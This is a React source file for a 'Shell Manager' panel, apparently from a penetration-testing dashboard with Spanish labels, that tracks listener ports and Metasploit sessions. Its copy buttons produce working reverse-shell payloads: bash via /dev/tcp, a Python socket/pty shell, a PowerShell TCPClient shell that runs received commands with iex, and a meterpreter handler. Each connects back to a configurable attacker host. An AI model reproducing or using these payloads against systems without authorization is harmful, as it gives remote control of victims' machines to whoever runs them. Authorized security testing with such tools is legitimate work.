import { useState, useEffect } from "react";
import { useWorkspace } from "../context/WorkspaceContext.jsx";

const AI = "http://localhost:7860";

const LISTENERS = [
  { port: 4444, label: "Primary",   color: "#32d74b" },
  { port: 4445, label: "Secondary", color: "#0a84ff" },
  { port: 4446, label: "Tertiary",  color: "#ffd60a" },
];

export default function ShellManager() {
  const [shells,   setShells]   = useState([]);
  const [sessions, setSessions] = useState({});
  const [loading,  setLoading]  = useState(false);
  const [lhost,    setLhost]    = useState("192.168.1.100");
  const { addSession, addEvent } = useWorkspace();

  useEffect(() => {
    refresh();
    const t = setInterval(refresh, 8000);
    return () => clearInterval(t);
  }, []);

  async function refresh() {
    setLoading(true);
    try {
      const [shellRes, sessRes] = await Promise.all([
        fetch(`${AI}/api/shells/list`).then(r => r.json()),
        fetch(`${AI}/api/msf-sessions`).then(r => r.json()).catch(() => ({ sessions: {} })),
      ]);
      setShells(shellRes.shells || []);
      setSessions(sessRes.sessions || {});
    } catch {}
    finally { setLoading(false); }
  }

  function copyCmd(port, type) {
    const cmds = {
      nc:      `nc -lvnp ${port}`,
      bash:    `bash -i >& /dev/tcp/${lhost}/${port} 0>&1`,
      python:  `python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("${lhost}",${port}));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")'`,
      msf:     `use exploit/multi/handler\nset PAYLOAD linux/x64/meterpreter/reverse_tcp\nset LHOST ${lhost}\nset LPORT ${port}\nrun`,
      powershell: `$c=New-Object Net.Sockets.TCPClient("${lhost}",${port});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s.Write([Text.Encoding]::ASCII.GetBytes($r),0,$r.Length)}`,
    };
    navigator.clipboard.writeText(cmds[type] || "");
  }

  const shellByPort = port => shells.find(s => s.port === port);

  const S = { width: "100%", background: "#04060d", border: "1px solid #1a2540", borderRadius: 5, padding: "6px 8px", color: "#c8ccd4", fontSize: 9, fontFamily: "'IBM Plex Mono',monospace" };

  return (
    <div style={{ display: "flex", flexDirection: "column", height: "100%", background: "#060810", fontFamily: "'IBM Plex Mono',monospace", overflowY: "auto" }}>
      {/* Header */}
      <div style={{ height: 44, display: "flex", alignItems: "center", gap: 10, padding: "0 16px", borderBottom: "1px solid #0e1424", flexShrink: 0 }}>
        <span style={{ fontSize: 16 }}>🐚</span>
        <span style={{ fontFamily: "'Orbitron',monospace", fontSize: 11, fontWeight: 900, color: "#32d74b", letterSpacing: 3 }}>SHELL MANAGER</span>
        <a href="https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md" target="_blank" rel="noopener noreferrer"
          style={{ fontSize: 7, padding: "2px 8px", background: "#0a84ff10", border: "1px solid #0a84ff30", borderRadius: 3, color: "#0a84ff", textDecoration: "none", letterSpacing: 0.5, fontFamily: "inherit" }}>
          📚 Cheatsheet
        </a>
        <div style={{ flex: 1 }} />
        <button onClick={refresh} disabled={loading}
          style={{ fontSize: 8, padding: "4px 12px", background: "#32d74b10", border: "1px solid #32d74b30", borderRadius: 4, color: "#32d74b", cursor: "pointer" }}>
          {loading ? "..." : "↻ REFRESH"}
        </button>
      </div>

      <div style={{ padding: 16, display: "flex", flexDirection: "column", gap: 16 }}>

        {/* LHOST config */}
        <div style={{ background: "#04060d", border: "1px solid #1a2540", borderRadius: 6, padding: 12 }}>
          <div style={{ fontSize: 8, color: "#4a5568", letterSpacing: 1, marginBottom: 6 }}>TU IP (LHOST)</div>
          <input value={lhost} onChange={e => setLhost(e.target.value)} style={{ ...S, width: 200 }} placeholder="192.168.1.100" />
        </div>

        {/* Listener ports */}
        <div>
          <div style={{ fontSize: 8, color: "#4a5568", letterSpacing: 1, marginBottom: 8 }}>PUERTOS LISTENER</div>
          <div style={{ display: "flex", gap: 10, flexWrap: "wrap" }}>
            {LISTENERS.map(({ port, label, color }) => {
              const sh = shellByPort(port);
              const alive = sh?.status === "listening";
              return (
                <div key={port} style={{ flex: 1, minWidth: 200, background: "#04060d", border: `1px solid ${alive ? color + "40" : "#1a2540"}`, borderRadius: 8, padding: 12 }}>
                  <div style={{ display: "flex", alignItems: "center", gap: 8, marginBottom: 10 }}>
                    <span style={{ width: 8, height: 8, borderRadius: "50%", background: alive ? color : "#2a3345", boxShadow: alive ? `0 0 6px ${color}` : "none" }} />
                    <span style={{ fontSize: 9, color: alive ? color : "#4a5568", fontWeight: 700 }}>{label}</span>
                    <span style={{ fontSize: 10, color: alive ? color : "#4a5568", fontFamily: "'Orbitron',monospace", marginLeft: "auto" }}>{port}</span>
                  </div>
                  <div style={{ fontSize: 7, color: alive ? "#32d74b" : "#ff2d55", letterSpacing: 1, marginBottom: 8 }}>
                    {alive ? "● ESCUCHANDO" : "○ CERRADO"}
                  </div>
                  <div style={{ fontSize: 7, color: "#3a4555", marginBottom: 6 }}>COPIAR PAYLOAD:</div>
                  <div style={{ display: "flex", gap: 4, flexWrap: "wrap" }}>
                    {["nc", "bash", "python", "powershell", "msf"].map(t => (
                      <button key={t} onClick={() => copyCmd(port, t)}
                        style={{ fontSize: 7, padding: "2px 7px", background: `${color}10`, border: `1px solid ${color}30`, borderRadius: 3, color: `${color}99`, cursor: "pointer" }}>
                        {t}
                      </button>
                    ))}
                  </div>
                </div>
              );
            })}
          </div>
        </div>

        {/* MSF Sessions */}
        <div>
          <div style={{ fontSize: 8, color: "#4a5568", letterSpacing: 1, marginBottom: 8 }}>SESIONES MSF ACTIVAS</div>
          {Object.keys(sessions).length === 0
            ? <div style={{ color: "#2a3345", fontSize: 9, padding: "16px 0" }}>Sin sesiones activas</div>
            : Object.entries(sessions).map(([id, s]) => (
              <div key={id} style={{ display: "flex", gap: 10, alignItems: "center", padding: "7px 10px", background: "#04060d", border: "1px solid #32d74b20", borderRadius: 5, marginBottom: 5 }}>
                <span style={{ fontSize: 9, color: "#32d74b", fontWeight: 700, minWidth: 24 }}>#{id}</span>
                <span style={{ fontSize: 8, color: "#0a84ff" }}>{s.type || "shell"}</span>
                <span style={{ fontSize: 8, color: "#c8ccd4", flex: 1 }}>{s.info || s.desc || "—"}</span>
                <span style={{ fontSize: 8, color: "#4a5568" }}>{s.tunnel_peer || ""}</span>
              </div>
            ))
          }
        </div>

        {/* Quick commands reference */}
        <div style={{ background: "#04060d", border: "1px solid #1a2540", borderRadius: 6, padding: 12 }}>
          <div style={{ fontSize: 8, color: "#4a5568", letterSpacing: 1, marginBottom: 8 }}>REFERENCIA RÁPIDA</div>
          {[
            ["Listener netcat", `nc -lvnp 4444`],
            ["Meterpreter handler", `use exploit/multi/handler`],
            ["Listar sesiones", `sessions -l`],
            ["Interactuar sesión 1", `sessions -i 1`],
          ].map(([label, cmd]) => (
            <div key={label} style={{ display: "flex", alignItems: "center", gap: 8, marginBottom: 5 }}>
              <span style={{ fontSize: 7, color: "#4a5568", minWidth: 130 }}>{label}</span>
              <code style={{ fontSize: 8, color: "#32d74b", background: "#02040a", padding: "2px 6px", borderRadius: 3, flex: 1, cursor: "pointer" }}
                onClick={() => navigator.clipboard.writeText(cmd)}>
                {cmd}
              </code>
            </div>
          ))}
        </div>
      </div>
    </div>
  );
}
